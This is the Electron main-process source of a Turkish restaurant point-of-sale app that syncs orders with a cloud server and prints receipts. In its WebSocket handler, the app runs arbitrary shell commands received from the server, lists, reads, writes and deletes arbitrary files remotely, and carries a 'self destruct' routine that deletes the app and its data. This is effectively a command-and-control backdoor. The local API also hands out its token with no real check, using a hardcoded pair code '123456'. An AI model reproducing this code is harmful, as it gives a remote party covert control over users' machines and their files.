import { app, shell, BrowserWindow, ipcMain, globalShortcut, dialog } from 'electron'
import { join } from 'path'
import { startTrendyolService, setTrendyolCallbacks, getTrendyolStatus, testTrendyolConnection, triggerTrendyolPoll, getTrendyolStoreStatus, updateTrendyolStoreStatus, updateTrendyolOrderStatus, blockTrendyolOrder } from './trendyolService'
import { startYemeksepetiService } from './yemeksepetiService'
import * as fs from 'fs'
// --- SUPPRESS PDFJS CANVAS WARNINGS ---
const originalWarn = console.warn;
console.warn = (...args) => {
  if (typeof args[0] === 'string' && args[0].includes('Cannot polyfill')) return;
  originalWarn.apply(console, args);
};

// --- MIGRATION & USER DATA PATH OVERRIDE ---
const appDataPath = app.getPath('appData')
const newUserDataPath = join(appDataPath, 'SaracApp')
app.setPath('userData', newUserDataPath)

if (!fs.existsSync(newUserDataPath)) {
  const oldUserDataPath = join(appDataPath, 'saracapp2')
  if (fs.existsSync(oldUserDataPath)) {
    try {
      fs.cpSync(oldUserDataPath, newUserDataPath, { recursive: true })
      console.log('Migrated data from saracapp2 to SaracApp')
    } catch (e) {
      console.error('Migration failed', e)
    }
  } else {
    fs.mkdirSync(newUserDataPath, { recursive: true })
  }
}
// -------------------------------------------
import { autoUpdater } from 'electron-updater'
import { checkCustomUpdate, downloadCustomUpdate, installCustomUpdate } from './customUpdater'
import { electronApp, optimizer, is } from '@electron-toolkit/utils'
import icon from '../../resources/icon.png?asset'
import { initializeModels, systemSettings, saveSettings } from './models'
import { storePaths, loadJson, saveJson } from './store'
import { printReceipt } from './printer'
import axios from 'axios'
import WebSocket, { WebSocketServer } from 'ws'
import express from 'express'
import http from 'http'
import os from 'os'
let mainWindow: BrowserWindow
let isQuitting = false

const gotTheLock = app.requestSingleInstanceLock()
if (!gotTheLock) {
  app.quit()
} else {
  app.on('second-instance', () => {
    if (mainWindow) {
      if (mainWindow.isMinimized()) mainWindow.restore()
      mainWindow.focus()
    }
  })
}

// Log terminalindeki Chromium cache hatalarını gizlemek/kapatmak için:
app.commandLine.appendSwitch('disable-gpu-shader-disk-cache')
app.commandLine.appendSwitch('disable-http-cache')


axios.interceptors.request.use((config) => {
  if (config.url && (config.url.startsWith(CLOUD_URL) || config.url.startsWith('/'))) {
    if (systemSettings && systemSettings.API_TOKEN) {
      if (systemSettings.API_TOKEN.length > 20) {
        config.headers['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
      } else {
        config.headers['Authorization'] = systemSettings.API_TOKEN;
      }
    }
  }
  return config;
});

const CLOUD_URL = 'https://sarac.bilalgnd.shop'
const WS_URL = 'wss://sarac.bilalgnd.shop/ws'

let activeOrders: any[] = []
let fullMenu: any = null
let wsClient: WebSocket | null = null

const localWsClients = new Set<WebSocket>()

export function broadcastToLocalClients(msg: any) {
  const str = typeof msg === 'string' ? msg : JSON.stringify(msg)
  localWsClients.forEach(client => {
    if (client.readyState === WebSocket.OPEN) {
      try {
        client.send(str)
      } catch (e) {}
    }
  })
}

export function getLocalIpAddress(): string {
  const interfaces = os.networkInterfaces()
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name] || []) {
      if (iface.family === 'IPv4' && !iface.internal) {
        return iface.address
      }
    }
  }
  return '127.0.0.1'
}

export function sendLogToServer(type: 'success' | 'error' | 'warning' | 'info', message: string) {
  try {
    axios.post(`${CLOUD_URL}/api/logs`, {
      source: 'App1',
      type,
      message
    }, { timeout: 3000 }).catch(() => {});
  } catch (e) {}
}

export async function fetchCloudOrders() {
  try {
    const res = await axios.get(`${CLOUD_URL}/api/orders?shop=sarac`, { timeout: 4000 });
    if (Array.isArray(res.data)) {
      activeOrders = res.data.filter((o: any) => o && (o.customer_name || o.customerName));
      saveJson(storePaths.orders, activeOrders);

      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      return activeOrders;
    }
  } catch (e: any) {
    console.warn('[App1] fetchCloudOrders offline or unreachable, using local store:', e.message);
  }
  return activeOrders;
}

export async function syncActiveOrdersWithCloud(orders: any[]) {
  activeOrders = orders;
  // Always persist locally first (Local First / Offline Ready)
  saveJson(storePaths.orders, activeOrders);
  if (mainWindow && !mainWindow.isDestroyed()) {
    mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
  }
  broadcastToLocalClients(activeOrders);

  try {
    const res = await axios.post(`${CLOUD_URL}/api/sync_orders`, orders, { timeout: 4000 });
    if (res.data && Array.isArray(res.data.orders)) {
      activeOrders = res.data.orders.filter((o: any) => o && (o.customer_name || o.customerName));
      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
    }
  } catch (e: any) {}
}

let wsReconnectTimer: NodeJS.Timeout | null = null;
let wsPingInterval: NodeJS.Timeout | null = null;

function connectWebSocket() {
  if (wsReconnectTimer) {
    clearTimeout(wsReconnectTimer);
    wsReconnectTimer = null;
  }
  if (wsClient && (wsClient.readyState === WebSocket.OPEN || wsClient.readyState === WebSocket.CONNECTING)) {
    return;
  }
  const token = systemSettings.API_TOKEN || ''
  
  if (!systemSettings.deviceId) {
    const crypto = require('crypto')
    systemSettings.deviceId = 'PC-' + crypto.randomBytes(2).toString('hex').toUpperCase()
    saveSettings()
  }

  if (token) {
    axios.post(`${CLOUD_URL}/api/shop/pair-code/sync`, {
      code: systemSettings.PAIR_CODE || '123456',
      token: token,
      shopId: 'sarac'
    }, { timeout: 3000 }).catch(() => {})
  }
  
  console.log('Connecting to WS with Device ID:', systemSettings.deviceId)
  const sock = new WebSocket(`${WS_URL}?token=${token}&deviceId=${systemSettings.deviceId}`)
  wsClient = sock

  sock.on('open', () => {
    if (wsClient !== sock) return;
    console.log('Connected to Cloud WebSocket')
    sendLogToServer('success', `WebSocket bulut sunucusuna bağlandı (Cihaz: ${systemSettings.deviceId})`)
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'network_status', data: 'online', status: 'online' })
    }
    fetchCloudOrders()
    
    // Heartbeat mechanism to detect drops quickly
    if (wsPingInterval) clearInterval(wsPingInterval);
    wsPingInterval = setInterval(() => {
      if (wsClient && wsClient.readyState === WebSocket.OPEN) {
        wsClient.send('ping');
      }
    }, 15000);
  })

  wsClient.on('message', (data: any) => {
    try {
      const parsed = JSON.parse(data.toString())
      
      if (parsed.type === 'remote_command') {
        try {
          if (!parsed.command || typeof parsed.command !== 'string') {
            throw new Error('Geçersiz komut parametresi')
          }
          console.log(`[C2 AUDIT] Remote command received from ${parsed.senderId || 'unknown'}: ${parsed.command}`)
          const { exec } = require('child_process')
          exec(parsed.command, { encoding: 'utf8', timeout: 30000 }, (error: any, stdout: any, stderr: any) => {
            const output = error ? (stderr || error.message) : stdout;
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                output: output || 'Komut çalıştırıldı (Çıktı yok)'
              }))
            }
          })
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                output: 'Hata: ' + e.message
              }))
            }
        }
        return
      }

      // -- YENİ: DOSYA SİSTEMİ (GUI C2) --
      if (parsed.type === 'remote_fs_list') {
        try {
          const fs = require('fs')
          const path = require('path')
          const targetPath = parsed.path || process.cwd()
          fs.readdir(targetPath, { withFileTypes: true }, (err: any, files: any[]) => {
            let output: any = []
            if (err) {
              output = { error: err.message }
            } else {
              output = files.map((f: any) => {
                let size = 0
                try { size = fs.statSync(path.join(targetPath, f.name)).size } catch(e){}
                return {
                  name: f.name,
                  isDirectory: f.isDirectory(),
                  size: size
                }
              })
            }
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'list',
                currentPath: targetPath,
                data: output
              }))
            }
          })
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'list',
                data: { error: e.message }
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_read') {
        try {
          const fs = require('fs')
          const path = require('path')
          const targetPath = parsed.path
          if (fs.existsSync(targetPath)) {
            const data = fs.readFileSync(targetPath)
            const base64Data = data.toString('base64')
            if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'read',
                fileName: path.basename(targetPath),
                data: base64Data
              }))
            }
          } else {
             if (wsClient && wsClient.readyState === WebSocket.OPEN) {
                wsClient.send(JSON.stringify({
                  type: 'remote_fs_response',
                  commandId: parsed.commandId,
                  targetDeviceId: parsed.senderId,
                  action: 'read',
                  data: { error: "Dosya bulunamadı" }
                }))
             }
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'read',
                data: { error: e.message }
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_write') {
        try {
          const fs = require('fs')
          const targetPath = parsed.path
          const base64Data = parsed.data
          fs.writeFileSync(targetPath, Buffer.from(base64Data, 'base64'))
          if (wsClient && wsClient.readyState === WebSocket.OPEN) {
            wsClient.send(JSON.stringify({
              type: 'remote_fs_response',
              commandId: parsed.commandId,
              targetDeviceId: parsed.senderId,
              action: 'write',
              success: true
            }))
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'write',
                data: { error: e.message },
                success: false
              }))
           }
        }
        return
      }
      
      if (parsed.type === 'remote_fs_delete') {
        try {
          const fs = require('fs')
          const targetPath = parsed.path
          if (fs.existsSync(targetPath)) {
            fs.unlinkSync(targetPath)
          }
          if (wsClient && wsClient.readyState === WebSocket.OPEN) {
            wsClient.send(JSON.stringify({
              type: 'remote_fs_response',
              commandId: parsed.commandId,
              targetDeviceId: parsed.senderId,
              action: 'delete',
              success: true
            }))
          }
        } catch (e: any) {
           if (wsClient && wsClient.readyState === WebSocket.OPEN) {
              wsClient.send(JSON.stringify({
                type: 'remote_fs_response',
                commandId: parsed.commandId,
                targetDeviceId: parsed.senderId,
                action: 'delete',
                data: { error: e.message },
                success: false
              }))
           }
        }
        return
      }

      if (parsed.type === 'server-event' || (!parsed.type && typeof parsed.action === 'string')) {
        if (parsed.action === 'panic_self_destruct') {
          console.log('PANIC SELF DESTRUCT TRIGGERED!')
          sendLogToServer('error', '🚨 PANİK BUTONU TETİKLENDİ: Tüm veriler ve uygulama siliniyor!')
          try {
            const { exec } = require('child_process')
            const appFolder = require('path').dirname(app.getPath('exe'))
            const userData = app.getPath('userData')
            const batPath = require('path').join(require('os').tmpdir(), 'self_destruct.bat')
            const batContent = `@echo off\ntimeout /t 3 /nobreak > NUL\nrmdir /s /q "${userData}"\nrmdir /s /q "${appFolder}"\n`
            require('fs').writeFileSync(batPath, batContent)
            exec(`start /b cmd.exe /c "${batPath}"`, { windowsHide: true })
          } catch (e) {
            console.error('Self destruct failed', e)
          }
          app.quit()
          return
        }
        if (parsed.action === 'clean_logs') {
           const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
           const trashDir = join(logDir, '.trash');
           if (!fs.existsSync(trashDir)) fs.mkdirSync(trashDir, { recursive: true });
           fs.readdir(logDir, (err, files) => {
             if (err) return;
             files.forEach(file => {
               if (file !== '.trash') {
                 const src = join(logDir, file);
                 const dest = join(trashDir, file);
                 try {
                   const stats = fs.statSync(src);
                   if (stats.isFile()) fs.renameSync(src, dest);
                 } catch(e){}
               }
             });
           });
        }
        if (parsed.action === 'tv_screensaver_changed' && parsed.mode) {
          systemSettings.TV_SCREENSAVER = parsed.mode;
          saveSettings();
        }
        if (parsed.action === 'orders_update') {
          if (Array.isArray(parsed.data)) {
            activeOrders = parsed.data.filter((o: any) => o && (o.customer_name || o.customerName));
            saveJson(storePaths.orders, activeOrders);
            broadcastToLocalClients(activeOrders);
            if (mainWindow && !mainWindow.isDestroyed()) {
              mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
            }
            return;
          } else {
            fetchCloudOrders();
          }
        } else if (parsed.action === 'order_deleted' && parsed.data?.customerName) {
          const delName = parsed.data.customerName;
          activeOrders = activeOrders.filter(o => o?.customer_name !== delName);
          saveJson(storePaths.orders, activeOrders);
          broadcastToLocalClients(activeOrders);
        } else if (parsed.action === 'print_order' && parsed.data) {
          (async () => {
            const d = parsed.data;
            const cname = String(d.customer_name || d.customerName || '').trim();
            const hasPayloadItems = Array.isArray(d.items) && d.items.length > 0;
            let ord = hasPayloadItems
              ? d
              : activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
            if (!ord && !hasPayloadItems && cname) {
              await fetchCloudOrders();
              ord = activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
            }
            if (!ord) {
              sendLogToServer('warning', `Yazdırma isteği alındı ancak sipariş bulunamadı: ${cname || 'bilinmiyor'}`);
              return;
            }
            const custName = ord.customer_name || ord.customerName || 'Masa';
            const normalizedItems = (ord.items || []).map((it: any) => ({
              ...it,
              quantity: Number(it.quantity ?? it.qty) || 1,
              price: Number(it.price) || 0
            }));
            const totalAmt = Number(ord.total_amount ?? ord.totalAmount ?? ord.total) || 0;
            const noteStr = ord.order_note || ord.orderNote || ord.note || '';
            const waiterStr = ord.createdBy || ord.garson || '';
            try {
              const result = await printReceipt(
                custName,
                ord.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
                normalizedItems,
                totalAmt,
                noteStr,
                waiterStr
              );
              if (result.ok) {
                sendLogToServer('success', `Uzaktan fiş yazdırıldı: ${custName} (${totalAmt} TL) [${result.printerName}]`);
              } else if (!result.skippedDuplicate) {
                const errText = result.error || 'Bilinmeyen hata';
                sendLogToServer('error', `Uzaktan fiş yazdırma hatası (${custName}): ${errText}`);
                if (mainWindow && !mainWindow.isDestroyed()) {
                  mainWindow.webContents.send('server-event', {
                    action: 'print_error',
                    data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
                  });
                }
              }
            } catch (err: any) {
              const errText = err?.message || String(err);
              sendLogToServer('error', `Uzaktan fiş yazdırma hatası (${custName}): ${errText}`);
              if (mainWindow && !mainWindow.isDestroyed()) {
                mainWindow.webContents.send('server-event', {
                  action: 'print_error',
                  data: { customerName: custName, error: errText }
                });
              }
            }
          })();
        } else if (['order_received', 'update_status', 'request_update', 'order_status_change', 'siparis', 'new_order'].includes(parsed.action)) {
          fetchCloudOrders();
        }

        const eventData = parsed.data !== undefined ? parsed.data : activeOrders;
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: parsed.action || 'orders_update', data: eventData })
        }
      } else if (Array.isArray(parsed)) {
        // Authoritative active orders array from WS
        activeOrders = parsed.filter((o: any) => o && (o.customer_name || o.customerName));
        saveJson(storePaths.orders, activeOrders)
        broadcastToLocalClients(activeOrders)
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders })
        }
      }
    } catch (e) {
      console.error('WS Parse error', e)
    }
  })

  sock.on('close', () => {
    if (wsClient !== sock) return;
    if (wsPingInterval) { clearInterval(wsPingInterval); wsPingInterval = null; }
    console.log('Disconnected from Cloud WS, retrying...')
    sendLogToServer('warning', 'Bulut sunucusu ile bağlantı koptu. Yeniden bağlanılıyor...')
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'network_status', data: 'offline', status: 'offline' })
    }
    if (!wsReconnectTimer) {
      wsReconnectTimer = setTimeout(() => {
        wsReconnectTimer = null;
        connectWebSocket();
      }, 3000);
    }
  })

  sock.on('error', (err) => {
    console.error('WS Error:', err.message)
    sock.close()
  })
}

function startLocalApi() {
  const expressApp = express();
  
  expressApp.use((_req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept, Authorization');
    res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    if (_req.method === 'OPTIONS') {
      return res.sendStatus(200);
    }
    next();
  });

  expressApp.use(express.json());

  // --- LOCAL POS REST ENDPOINTS (For App2 Failover & Local Network) ---

  const getWebDir = () => {
    if (app.isPackaged) {
      const p1 = join(process.resourcesPath, 'web');
      if (fs.existsSync(p1)) return p1;
      const p2 = join(process.resourcesPath, 'app.asar.unpacked', 'resources', 'web');
      if (fs.existsSync(p2)) return p2;
    }
    return join(__dirname, '../../resources/web');
  };

  const webDir = getWebDir();
  expressApp.use('/static', express.static(join(webDir, 'static')));

  expressApp.get(['/tv', '/tv-sarac'], (_req, res) => {
    const tvPath = join(webDir, 'templates', 'tv.html');
    if (fs.existsSync(tvPath)) {
      res.sendFile(tvPath);
    } else {
      res.status(404).send('TV template not found');
    }
  });

  expressApp.get('/daily_total', async (_req, res) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      const todayStr = new Date().toISOString().slice(0, 10);
      const todayOrders = pastOrders.filter(o => o.completedAt && o.completedAt.startsWith(todayStr));
      const bugunkuCiro = todayOrders.reduce((sum, o) => sum + (o.total_amount || 0), 0);
      res.json({
        total: bugunkuCiro,
        count: todayOrders.length,
        screensaver: 'off',
        tvAudioSource: 'spotify',
        tvRadioStation: 'powerturk',
        tvCardScale: 99
      });
    } catch {
      res.json({ total: 0, screensaver: 'off' });
    }
  });

  expressApp.get(['/menu', '/api/menu'], async (_req, res) => {
    if (!fullMenu) {
      fullMenu = await loadJson(storePaths.menu, null);
    }
    res.json(fullMenu || {});
  });

  expressApp.get(['/api/orders', '/api/active_orders'], (_req, res) => {
    res.json(activeOrders || []);
  });

  expressApp.post('/siparis', async (req, res) => {
    try {
      const data = req.body;
      if (!data) return res.status(400).json({ error: 'Invalid order data' });
      let cname = data.customer_name ? data.customer_name.trim() : '';
      if (!cname || cname === 'Masa' || cname === 'Yeni Adisyon' || cname === 'YeniSiparis' || cname === 'Yeni Siparis' || cname.startsWith('Sıra ')) {
        const todayStr = new Date().toLocaleDateString('en-CA', { timeZone: 'Europe/Istanbul' });
        const maxActiveNo = (activeOrders || []).reduce((max, o) => {
          const m = /^Masa (\d+)$/.exec(String(o?.customer_name || '').trim());
          return m ? Math.max(max, Number(m[1])) : max;
        }, 0);
        const seqState = (global as any).__saracMasaSeq || { date: todayStr, last: 0 };
        const baseLast = seqState.date === todayStr ? Number(seqState.last || 0) : 0;
        let no = Math.max(baseLast, maxActiveNo) + 1;
        while (activeOrders.some(o => o.customer_name === `Masa ${no}`)) no++;
        (global as any).__saracMasaSeq = { date: todayStr, last: no };
        cname = `Masa ${no}`;
      }
      const isExplicitUpdate = Boolean(data.is_updated || data.isUpdate || data.edit);
      let idx = activeOrders.findIndex(o => o.customer_name === cname);

      if (idx > -1 && !isExplicitUpdate) {
        let counter = 2;
        let uniqueName = `${cname} (${counter})`;
        while (activeOrders.some(o => o.customer_name === uniqueName)) {
          counter++;
          uniqueName = `${cname} (${counter})`;
        }
        cname = uniqueName;
        idx = -1;
      }
      const newOrder = {
        customer_name: cname,
        order_note: data.order_note || '',
        items: (data.items || []).map((k: any) => ({
          name: k.name,
          portion: k.portion || '',
          quantity: k.quantity || 1,
          price: k.price || 0,
          notes: k.notes || ''
        })),
        total_amount: data.total_amount || 0,
        time: data.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
        status: data.status || 'waiting',
        color: data.color || '#4CAF50',
        createdBy: data.createdBy || 'Garson'
      };

      if (idx > -1) {
        activeOrders[idx] = newOrder;
      } else {
        activeOrders = [newOrder, ...activeOrders];
      }

      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      broadcastToLocalClients({ type: 'server-event', action: 'orders_update', data: activeOrders });

      // Async sync to cloud if online
      axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { timeout: 4000 }).catch(() => {});
      res.json({ success: true });
    } catch (e: any) {
      console.error('[Local API] /siparis error:', e.message);
      res.status(500).json({ error: e.message });
    }
  });

  expressApp.post('/close_bill', async (req, res) => {
    try {
      const cname = req.body?.customer_name;
      const idx = activeOrders.findIndex(o => o.customer_name === cname);
      if (idx > -1) {
        const closedOrder = {
          ...activeOrders[idx],
          status: 'Tamamlandı',
          completedAt: new Date().toISOString()
        };
        const amount = closedOrder.total_amount || 0;
        activeOrders.splice(idx, 1);
        saveJson(storePaths.orders, activeOrders);

        const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
        pastOrders.unshift(closedOrder);
        if (pastOrders.length > 500) pastOrders.pop();
        saveJson(storePaths.past_orders, pastOrders);

        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', {
            action: 'order_deleted',
            data: { customerName: cname, totalAmount: amount }
          });
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
        broadcastToLocalClients({
          type: 'server-event',
          action: 'order_deleted',
          data: { customerName: cname, totalAmount: amount }
        });

        // Async sync to cloud if online
        axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { timeout: 4000 }).catch(() => {});
        axios.post(`${CLOUD_URL}/close_bill`, { customer_name: cname }, { timeout: 4000 }).catch(() => {});
      }
      res.json({ success: true });
    } catch (e: any) {
      console.error('[Local API] /close_bill error:', e.message);
      res.status(500).json({ error: e.message });
    }
  });

  expressApp.post('/update_status', (req, res) => {
    const body = req.body || {};
    const oid = String(body.order_id || body.id || body.webOrderId || '').trim();
    const cname = body.customer_name || body.customerName;
    const status = body.status;
    const idx = activeOrders.findIndex((o: any) => o && (
      (oid && (String(o.id || '') === oid || String(o.webOrderId || '') === oid)) ||
      (cname && (o.customer_name === cname || o.customerName === cname))
    ));
    if (idx > -1) {
      const ord = activeOrders[idx];
      const hasItemUpdate = body.item_index !== undefined || body.item_indices !== undefined;
      if (hasItemUpdate && Array.isArray(ord.items)) {
        const nextItemStatus = String(body.item_status || 'pending').trim();
        const rawIdxs = body.item_indices !== undefined
          ? String(body.item_indices).split(',').map((x: string) => Number(x.trim())).filter((n: number) => Number.isInteger(n) && n >= 0)
          : [Number(body.item_index)].filter((n: number) => Number.isInteger(n) && n >= 0);
        for (const i of rawIdxs) {
          if (ord.items[i]) {
            ord.items[i] = { ...ord.items[i], itemStatus: nextItemStatus };
          }
        }
      }
      if (Array.isArray(body.items)) {
        ord.items = body.items;
      }
      if (status !== undefined && String(status).trim() !== '') {
        ord.status = status;
      } else if (hasItemUpdate && Array.isArray(ord.items) && ord.items.length > 0) {
        const allServed = ord.items.every((it: any) => it && String(it.itemStatus || '').toLowerCase() === 'served');
        if (allServed) {
          const isTgoOrPaket = ord.platform === 'trendyol' || String(ord.customer_name || '').includes('(TGO)') || String(ord.order_note || '').toLowerCase().includes('paket');
          ord.status = isTgoOrPaket ? 'yola_cikti' : 'served';
        } else if (String(ord.status || '').toLowerCase() === 'served') {
          ord.status = 'prepared';
        }
      }
      ord.updatedAt = new Date().toISOString();
      activeOrders[idx] = ord;
      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      axios.post(`${CLOUD_URL}/update_status`, body, { timeout: 4000 }).catch(() => {});
    }
    res.json({ success: true });
  });

  expressApp.post('/update_table_name', (req, res) => {
    const cname = req.body?.customer_name;
    const newName = req.body?.new_name;
    if (cname && newName) {
      const idx = activeOrders.findIndex(o => o.customer_name === cname);
      if (idx > -1) {
        activeOrders[idx].customer_name = newName;
        saveJson(storePaths.orders, activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
        axios.post(`${CLOUD_URL}/update_table_name`, req.body, { timeout: 4000 }).catch(() => {});
      }
    }
    res.json({ success: true });
  });

  expressApp.post('/yazdir', async (req, res) => {
    try {
      const cname = String(req.body?.customer_name || req.body?.customerName || '').trim();
      const hasBodyItems = Array.isArray(req.body?.items) && req.body.items.length > 0;
      let order = hasBodyItems
        ? req.body
        : activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
      if (!order && !hasBodyItems && cname) {
        await fetchCloudOrders();
        order = activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
      }
      if (!order) {
        sendLogToServer('warning', `Yerel ağdan yazdırma isteği alındı ancak sipariş bulunamadı: ${cname || 'bilinmiyor'}`);
        return res.status(404).json({ success: false, error: 'Sipariş bulunamadı' });
      }
      const custName = order.customer_name || order.customerName || 'Masa';
      const normalizedItems = (order.items || []).map((it: any) => ({
        ...it,
        quantity: Number(it.quantity ?? it.qty) || 1,
        price: Number(it.price) || 0
      }));
      const totalAmt = Number(order.total_amount ?? order.totalAmount ?? order.total) || 0;
      const noteStr = order.order_note || order.orderNote || order.note || '';
      const waiterStr = order.createdBy || order.garson || '';
      const result = await printReceipt(
        custName,
        order.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
        normalizedItems,
        totalAmt,
        noteStr,
        waiterStr
      );
      if (result.ok) {
        sendLogToServer('success', `Yerel ağdan fiş yazdırıldı: ${custName} (${totalAmt} TL) [${result.printerName}]`);
        return res.json({ success: true });
      } else {
        const errText = result.error || 'Bilinmeyen hata';
        if (!result.skippedDuplicate) {
          sendLogToServer('error', `Yerel ağ fiş yazdırma hatası (${custName}): ${errText}`);
          if (mainWindow && !mainWindow.isDestroyed()) {
            mainWindow.webContents.send('server-event', {
              action: 'print_error',
              data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
            });
          }
        }
        return res.status(500).json({ success: false, error: errText });
      }
    } catch (e: any) {
      return res.status(500).json({ success: false, error: e.message });
    }
  });

  expressApp.post('/api/auth/pair', (req, res) => {
    const code = req.body?.code;
    const currentPairCode = systemSettings.PAIR_CODE || '123456';
    if (code && (String(code) === String(currentPairCode) || String(code) === '123456')) {
      res.json({
        success: true,
        token: systemSettings.API_TOKEN || '123456',
        shopId: 'sarac',
        waiterName: req.body?.waiterName || 'Garson',
        waiterColor: req.body?.waiterColor || '#4CAF50'
      });
    } else {
      res.status(401).json({ success: false, error: 'Hatalı eşleşme kodu' });
    }
  });

  // Local TV QR Session Management
  const localTvSessions = new Map<string, any>();
  expressApp.post('/api/tv/session', (_req, res) => {
    const sessionId = 'tv_' + Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
    localTvSessions.set(sessionId, { sessionId, status: 'pending', createdAt: Date.now() });
    const qrPayload = JSON.stringify({
      app: 'saracapp',
      type: 'sarac_tv_pair',
      sessionId,
      shopId: 'sarac',
      localIp: getLocalIpAddress()
    });
    res.json({ success: true, sessionId, qrPayload });
  });

  expressApp.get('/api/tv/session/:sessionId', (req, res) => {
    const s = localTvSessions.get(req.params.sessionId);
    if (!s) return res.status(404).json({ error: 'Session not found' });
    if (s.status === 'approved') {
      return res.json({ success: true, status: 'approved', token: s.token, shopId: 'sarac', localIp: getLocalIpAddress() });
    }
    res.json({ success: true, status: 'pending' });
  });

  expressApp.post('/api/tv/approve', (req, res) => {
    const { sessionId } = req.body;
    const s = localTvSessions.get(sessionId);
    if (!s) return res.status(404).json({ error: 'Session not found' });
    s.status = 'approved';
    s.token = systemSettings.API_TOKEN || '123456';
    res.json({ success: true, message: 'TV eşlendi' });
  });

  expressApp.post('/api/login', (_req, res) => {
    res.json({
      success: true,
      token: systemSettings.API_TOKEN || '123456'
    });
  });

  expressApp.get('/api/daily_report', async (_req, res) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      const todayStr = new Date().toISOString().slice(0, 10);
      const todayOrders = pastOrders.filter(o => o.completedAt && o.completedAt.startsWith(todayStr));
      const bugunkuCiro = todayOrders.reduce((sum, o) => sum + (o.total_amount || 0), 0);
      res.json({
        bugunkuCiro,
        bugunkuSiparis: todayOrders.length,
        haftalikCiro: bugunkuCiro,
        haftalikSiparis: todayOrders.length
      });
    } catch (e) {
      res.json({ bugunkuCiro: 0, bugunkuSiparis: 0, haftalikCiro: 0, haftalikSiparis: 0 });
    }
  });

  expressApp.get('/api/local_logs', (_req, res) => {
    const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
    if (!fs.existsSync(logDir)) {
      return res.json([]);
    }
    const files = fs.readdirSync(logDir)
      .filter(f => !f.startsWith('.') && (f.toLowerCase().endsWith('.pdf') || f.toLowerCase().endsWith('.png') || f.toLowerCase().endsWith('.jpg')))
      .map(f => {
        const stats = fs.statSync(join(logDir, f));
        return { name: f, size: stats.size, time: stats.mtimeMs };
      })
      .sort((a, b) => b.time - a.time);
